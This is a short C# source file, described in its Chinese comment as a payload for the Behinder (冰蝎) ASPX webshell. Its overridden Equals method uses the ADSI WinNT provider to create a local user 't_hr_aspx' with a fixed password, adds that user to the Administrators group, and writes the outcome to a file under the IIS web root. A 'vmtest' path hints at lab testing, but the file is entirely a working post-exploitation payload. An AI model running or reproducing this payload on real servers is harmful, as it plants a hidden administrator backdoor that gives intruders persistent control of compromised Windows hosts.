using System;

// 冰蝎 ASPX 建号 payload：Equals(Page) 里用 DirectoryServices(ADSI WinNT provider)
// 建用户 t_hr_aspx + 加入 Administrators，结果写 C:\inetpub\wwwroot\vmtest\aspx_adduser_result.txt
public class U
{
    public override bool Equals(object o)
    {
        string result = "";
        try
        {
            var de = new System.DirectoryServices.DirectoryEntry("WinNT://.,computer");
            var nu = de.Children.Add("t_hr_aspx", "user");
            nu.Invoke("SetPassword", "Test1234!");
            nu.CommitChanges();
            result += "USER-CREATED ";
            var grp = new System.DirectoryServices.DirectoryEntry("WinNT://./Administrators,group");
            grp.Invoke("Add", new object[] { "WinNT://" + Environment.MachineName + "/t_hr_aspx,user" });
            grp.CommitChanges();
            result += "GROUP-ADDED";
        }
        catch (Exception ex)
        {
            result += "ERR: " + ex.ToString();
        }
        try { System.IO.File.WriteAllText(@"C:\inetpub\wwwroot\vmtest\aspx_adduser_result.txt", result); } catch { }
        return true;
    }
}
